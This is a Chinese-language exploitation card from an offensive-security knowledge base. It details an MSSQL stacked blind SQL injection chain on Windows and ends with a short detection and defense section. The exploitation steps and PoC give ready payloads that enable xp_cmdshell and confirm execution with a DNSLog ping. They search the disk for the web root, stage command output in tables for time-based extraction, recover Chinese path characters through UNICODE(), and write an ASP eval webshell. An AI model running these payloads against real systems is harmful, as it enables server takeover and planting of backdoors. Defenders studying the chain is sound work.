---
id: web-generic-sqli-mssql-xpcmdshell-for-r-path-discovery-unicode-table
title: MSSQL 无回显注入：xp_cmdshell for /r 定位 Web 绝对路径，表暂存输出并用 UNICODE 二段提取中文路径
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-xpcmdshell-for-r-webroot-path-discovery
aliases:
- MSSQL 找网站绝对路径
- xp_cmdshell for /r
- insert exec xp_cmdshell 输出入表
- UNICODE 提取中文路径
- 无回显注入写 webshell
tags:
- sqli
- mssql
- xp-cmdshell
- stacked-queries
- webshell
- path-discovery
- unicode
- windows
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V823
  verified_at: '2026-11-15T17:52:43+08:00'
  notes: 已对照原文全文与 15 张图核对：sa/WAITFOR 判定、sp_configure 开启 xp_cmdshell、DNSLog ping、for /r "C:\" %i in (165009984088945243.bmp*) 全盘定位、create table path+waitfor、insert into path(pathh) exec master..xp_cmdshell 暂存输出、ASCII 盲注读路径遇中文输出 ???、UNICODE('茜')=33564、declare/unicode(substring()) 写入 Cn 后再盲注读出 32593 的过程与原文/截图一致；CS 上线被 AV 拦截、拖库爆破失败按未打通跳过合理。修正并同步两处正文：eval request(chr(35)) 落盘 .asp 属 ASP/VBScript 一句话（原文称 aspx 马），以及 ASCII() 处理非 ASCII 的表述改为按代码页字节/回显 ???；未验证点：原文未贴最终 echo 写马后的连接截图，frontmatter 无 sources/source_url；注入技术类不适用 affected_versions。dedup：与 xp_dirtree、stacked xp_cmdshell、sp_makewebtask、dnslog 卡均非同链，新增成立；dup-scan 无涉及 pair。
---

## 一句话结论

在 sysadmin + 堆叠注入的 MSSQL 站点拿不到报错路径时，可先上传一张唯一命名的图片，再通过 `xp_cmdshell` 执行 `for /r "C:\" %i in (文件名*) do @echo %i` 全盘定位该文件；由于命令输出不回显，用 `INSERT INTO 表 EXEC master..xp_cmdshell '...'` 把输出暂存进数据库表，再用盲注读出路径；路径中的中文用 `UNICODE(SUBSTRING(...))` 写入另一张表后分步提取，最后 `echo` 写 ASP 一句话 webshell（原文称 aspx 马，实际落盘 `.asp`、内容为 `eval request(...)` 的 ASP/VBScript 语法）。

## 原理

- **注入前提**：注入点可堆叠（`;` 分隔多条语句）且当前登录是 `sysadmin`（`SELECT IS_SRVROLEMEMBER('sysadmin')` 为 1），可开启并调用 `xp_cmdshell`：`sp_configure 'show advanced options',1;RECONFIGURE;sp_configure 'xp_cmdshell',1;RECONFIGURE`。
- **定位 Web 根目录**：Windows `cmd` 的 `for /r "C:\" %i in (pattern) do @echo %i` 会递归遍历 `C:\`，输出匹配文件的完整路径。先通过站点上传点上传一张内容/文件名唯一的图片（如时间戳命名的 bmp），服务器上该文件唯一，`for /r` 即可枚举出它的绝对路径，从而得到 Web 目录。
- **无回显问题的绕过**：SQL 注入页面不回显命令输出。MSSQL 允许 `INSERT INTO <表>(<列>) EXEC master..xp_cmdshell '<命令>'`，把 xp_cmdshell 的每一行输出作为行插入表中；随后用盲注（`ASCII(SUBSTRING((SELECT TOP 1 col FROM tbl),i,1))` + `WAITFOR DELAY`）逐字符读取。
- **中文路径问题**：`ASCII()` 作用在 varchar 上按当前代码页字节取值、页面回显中文会变成 `???`，直接按 ASCII 盲注无法还原中文。可先把路径按位置转成 Unicode 码点写入另一张表：
  ```sql
  declare @a varchar(100); declare @b varchar(100);
  select @a=(select top 1 pathh from path);
  select @b=(select unicode(substring(@a,<i>,1)));
  insert into Cn(unicode) values(@b);
  ```
  然后用同样的 ASCII 盲注读 `Cn` 表中的十进制码点（如 `32593`），最后把码点按 Unicode 解码还原中文路径。
- **写 webshell**：拿到绝对路径后，`exec master..xp_cmdshell 'echo ^<%eval request(chr(35))%^> > C:\inetpub\...\a.asp'`。`^` 用于转义 cmd 的 `<`/`>` 重定向符，`chr(35)` 避免在 SQL/引号处理中直接出现 `#`；文件内容为 ASP/VBScript 一句话（原文称 aspx 马，但语法与扩展名均为 ASP）。
- 整条链解决的是“有命令执行但无回显、且路径含中文”的实战障碍，不依赖数据库报错或文件读取。

## 触发条件

- MSSQL 注入点支持堆叠语句，当前数据库会话为 `sysadmin`；`xp_cmdshell` 可开启（或被管理员开启）。
- Windows 主机（`for /r`、`echo` 重定向为 cmd 语法），SQL Server 服务账户对 Web 目录有写权限。
- 站点存在可上传图片/文件的点，且上传文件名或内容可唯一识别。
- 注入点可观察时间延迟（用于盲注与建表/插入结果判断）。

## 利用步骤

1. 判断权限与组件：`admin';if(1=(select is_srvrolemember('sysadmin'))) WAITFOR DELAY '0:0:5';--`；用 `master.dbo.sysobjects` 判断 `xp_cmdshell` 是否开启，未开启则 `sp_configure` 打开。
2. 用 DNSLog 验证命令执行：`admin';exec master..xp_cmdshell 'ping <dnslog>';--`。
3. 通过站点上传点上传唯一命名的图片（如 `165009984088945243.bmp`），记住文件名。
4. 建表暂存路径（带延时确认）：`admin';create table path(pathh varchar(100)) waitfor delay'0:0:5';--`。
5. 执行全盘查找并插入表：`admin';insert into path(pathh) exec master..xp_cmdshell 'for /r "C:\" %i in (<文件名>*) do @echo %i'waitfor delay '0:0:5';--`。
6. 盲注读取 `path` 表：`admin';if ascii(SUBSTRING((select top 1 pathh from path),<i>,1))=<ch> waitfor delay'0:0:5';--`，遇中文时暂停。
7. 建第二张表 `Cn(unicode varchar(100))`，按字符位置把 `UNICODE(SUBSTRING(路径,i,1))` 插入 `Cn`，再同样盲注读出十进制码点并 Unicode 解码，拼出完整中文路径。
8. 写入 ASP 一句话 webshell（原文称 aspx 马）：`exec master..xp_cmdshell 'echo ^<%eval request(chr(35))%^> > <路径>\a.asp'`，访问验证。

## PoC

```sql
-- 权限与 xp_cmdshell
admin';if(1=(select is_srvrolemember('sysadmin'))) WAITFOR DELAY '0:0:5';--
admin';exec master..xp_cmdshell 'ping <dnslog>';--

-- 建表 + 全盘查找并暂存输出
admin';create table path(pathh varchar(100)) waitfor delay'0:0:5';--
admin';insert into path(pathh) exec master..xp_cmdshell 'for /r "C:\" %i in (165009984088945243.bmp*) do @echo %i'waitfor delay '0:0:5';--

-- 盲注读路径（i 为位置，ch 为 ASCII 候选）
admin';if ascii(SUBSTRING((select top 1 pathh from path),<i>,1))=<ch> waitfor delay'0:0:5';--

-- 中文：把路径第 i 个字符的 Unicode 码点写入 Cn，再读 Cn
declare @a varchar(100); declare @b varchar(100);
select @a=(select top 1 pathh from path);
select @b=(select unicode(substring(@a,<i>,1)));
insert into Cn(unicode) values(@b);
admin';if ascii(SUBSTRING((select top 1 unicode from Cn),<j>,1))=<ch> waitfor delay'0:0:5';--

-- 写 webshell
exec master..xp_cmdshell 'echo ^<%eval request(chr(35))%^> > C:\inetpub\...\a.asp';
```

说明：`for /r` 的 `%i` 在 SQL 字符串中直接写；`waitfor delay` 是判断建表/插入/盲注命中的手段；不同站点的注入闭合方式与参数名需调整。

## 变体与关联

- 变体：不只查找图片，也可查找已知存在的站点文件（如 `web.config`、`global.asax`）的多个副本，交叉确认 Web 根目录。
- 变体：若数据库支持错误回显，可直接 `SELECT ... EXEC` 或报错注入取路径，无需建表；若可读文件，也可用 `OPENROWSET`/日志等路径。
- 变体：写 webshell 也可用 `CertUtil`/PowerShell 下载、`bcp` 导出；`echo` 方式简单但受 cmd 转义与 AV 影响。
- 关联：[[web-generic-sqli-mssql-stacked-xp-cmdshell]]（堆叠注入开启 xp_cmdshell 的基础链路）、[[pentest-privilege-escalation-db-command-charset-gbk-utf8]]（`UNICODE()`/`NCHAR()` 处理中文与字符集问题的通用方法）。
- 边界：非 sysadmin、xp_cmdshell 无法开启、SQL Server 服务账户对 Web 目录无写权限、或站点禁用上传时失效。

## 检测与防御

- 检测：SQL 中出现 `xp_cmdshell`、`for /r`、`sp_configure`、`WAITFOR DELAY` 组合；数据库中新增可疑表（`path`、`Cn` 之类）与被 insert 的命令输出；Web 目录出现新 `a.asp`/`a.aspx` 文件。
- 检测：SQL Server 日志与 TDS 流量中的 xp_cmdshell 调用；cmd 子进程中的 `for /r` 全盘遍历（高 IO/长耗时）。
- 防御：最小权限数据库账号（禁用 sysadmin 给 Web 应用）、保持 xp_cmdshell 关闭、参数化查询消除注入；Web 目录与数据库服务账户权限分离；上传目录禁止脚本执行。
- 响应：删除新增表与 webshell、关闭 xp_cmdshell、排查服务账户子进程与出站连接、轮换数据库凭据。
